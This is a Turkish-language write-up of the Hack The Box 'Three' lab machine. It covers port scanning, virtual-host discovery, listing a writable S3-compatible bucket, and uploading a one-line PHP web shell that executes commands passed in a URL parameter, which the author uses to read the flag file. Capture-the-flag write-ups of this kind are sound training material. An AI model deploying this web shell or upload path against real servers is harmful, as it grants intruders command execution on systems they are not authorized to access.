---
description: "Web sitesinin arkasında yazılabilir, S3 uyumlu bir bucket var: yüklenen PHP dosyasını web sunucusu çalıştırıyor ve www-data olarak komut çalıştırma sağlıyor."
---

## Tamamlama kanıtı

![Tamamlama kanıtı](../../assets/imported/htb-three/00-completion-proof.png)

## Genel bakış

Three, Hack The Box Starting Point'te Çok kolay seviyesinde bir makine. Yol, web ve sanal host keşfini S3 uyumlu bir depolama servisiyle birleştiriyor. Yazılabilir bir bucket, web sitesi üzerinden bir PHP dosyası sunmaya izin veriyor; bu da web sunucusu hesabıyla komut çalıştırmayı ve laboratuvar bayrağının alınmasını sağlıyor.

## Amaç

Açık servisleri belirlemek, S3 alt alan adını bulmak, bucket'ı incelemek ve gösterilen web çalıştırma yolunu kullanarak `/var/www/` altındaki bayrağı almak.

## Kapsam ve kanıtlar

Bu writeup, yetkili Hack The Box Starting Point hedefi üzerinde yapılan çalışmayı belgeliyor. Hedef adresi `<target-ip>` olarak gösterildi, bayrak bilerek yazılmadı. Ekran görüntüleri adımların gerçekleştiği sırayla verildi; tamamlama kanıtı en başta.

## 1. Hedefi tara

Tüm TCP portlarını taramakla başladım:

```bash
nmap -Pn -p- -T4 --min-rate 2000 <target-ip>
```

![Servis taraması](../../assets/imported/htb-three/01-service-scan.png)

Tarama iki açık TCP port buldu: 22'de SSH ve 80'de HTTP. Bu makinede asıl giriş noktası web servisiydi.

## 2. Web sitesini incele ve host adlarını çözümle

Site kendini **The Toppers** olarak tanıtıyordu ve iletişim bilgilerinde `thetoppers.htb` alan adı geçiyordu. Bu laboratuvar adı genel DNS'te çözülmediği için hedef adresini yerelde `/etc/hosts` dosyasına ekledim. Sonradan bulunan S3 sanal hostu da kendi satırını istiyor:

```text
<target-ip> thetoppers.htb
<target-ip> s3.thetoppers.htb
```

![Hosts dosyası ve web uygulaması](../../assets/imported/htb-three/02-hosts-and-web-application.png)

Laboratuvar yeniden başlatıldığında makinenin adresi değişebilir, bu yüzden `<target-ip>` yerine HTB'nin gösterdiği adres yazılmalı.

## 3. Sanal hostları keşfet

Gobuster'ın sanal host modunu yaygın bir alt alan adı listesiyle çalıştırdım:

```bash
gobuster vhost \
  -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -u http://thetoppers.htb \
  --append-domain
```

![Sanal host ve S3 durumu](../../assets/imported/htb-three/03-vhost-and-s3-status.png)

Gobuster `s3.thetoppers.htb` adresini buldu. Bu adrese doğrudan gidince `{"status":"running"}` döndü; servis çalışıyordu.

## 4. S3 bucket'ını incele

Bulunan uç nokta bir Amazon S3 servisi gibi davranıyordu. AWS CLI'yi bu laboratuvarın kabul ettiği yer tutucu kimlik bilgileriyle kullandım ve özel uç noktayı açıkça belirttim:

```bash
AWS_ACCESS_KEY_ID=test AWS_SECRET_ACCESS_KEY=test \
  aws --endpoint-url=http://s3.thetoppers.htb s3 ls s3://thetoppers.htb
```

![S3 bucket içeriği](../../assets/imported/htb-three/04-s3-bucket-contents.png)

Bucket'ta `images/`, `.htaccess` ve `index.php` vardı. Bucket adının sitenin alan adıyla aynı olması, yüklenen nesnelerin site üzerinden sunulabileceğini düşündürdü.

## 5. Bir PHP komut dosyası yükle

Bucket'a yüklenen bir PHP dosyasının site üzerinden çalışıp çalışmadığını görmek için küçük bir komut dosyası oluşturup yükledim:

<pre><code>printf '%s\n' '&lt;?php system(&#36;_GET[&quot;cmd&quot;]); ?&gt;' &gt; shell.php</code></pre>

```bash
AWS_ACCESS_KEY_ID=test AWS_SECRET_ACCESS_KEY=test \
  aws --endpoint-url=http://s3.thetoppers.htb s3 cp shell.php s3://thetoppers.htb/shell.php
```

Dosyayı ana site üzerinden zararsız bir kimlik kontrolüyle çağırdım:

```text
http://thetoppers.htb/shell.php?cmd=whoami
```

![PHP yükleme ve komut çalıştırma](../../assets/imported/htb-three/05-php-upload-and-command-execution.png)

Yanıt `www-data` oldu. Bu, yüklenen PHP dosyasının web sunucusu tarafından yorumlandığını ve komutun web servisi hesabının yetkileriyle çalıştığını doğruladı.

## 6. Bayrağı al

Aynı dosyayla istenen bayrak dosyasını okudum:

```text
http://thetoppers.htb/shell.php?cmd=cat%20/var/www/flag.txt
```

![Bayrağın alınması](../../assets/imported/htb-three/06-flag-retrieval.png)

Yanıtta bayrak vardı, HTB'ye gönderdim. Değeri burada yazılmadı.

## Teknik analiz

Asıl sorun, yükleme kabul eden S3 uyumlu bir bucket ile yüklenen PHP dosyalarını çalıştırılabilir kod olarak sunan bir web sitesinin bir araya gelmesiydi. Script, `cmd` parametresini işletim sistemine iletiyor ve `www-data` olarak komut çalıştırma sağlıyordu. Kanıtlar web hesabıyla komut çalıştırmayı ve istenen bayrak dosyasına erişimi gösteriyor; etkileşimli bir shell ya da root shell elde edildiğini göstermiyor.

## Öğrendiklerim

- Hangi servise bakacağını seçmeden önce tüm TCP portlarını tara.
- DNS çözmüyorsa bulunan laboratuvar host adlarını yerel hosts dosyasına ekle.
- Sanal host keşfinde yanıt kodlarını ve boyutlarını karşılaştır; HTTP 404 bile bir adayı ayırt edebilir.
- AWS dışı, S3 uyumlu bir servise bağlanırken AWS CLI'nin `--endpoint-url` seçeneğini kullan.
- Yüklenen dosyalar web sunucusunda çalıştırılabiliyorsa, yazılabilir web depolamasını ciddi bir risk olarak gör.

## Sonuç

Three Starting Point hedefi başarıyla tamamlandı. Gönderilen bayrak ve hedef adresi bu writeup'ta yer almıyor.
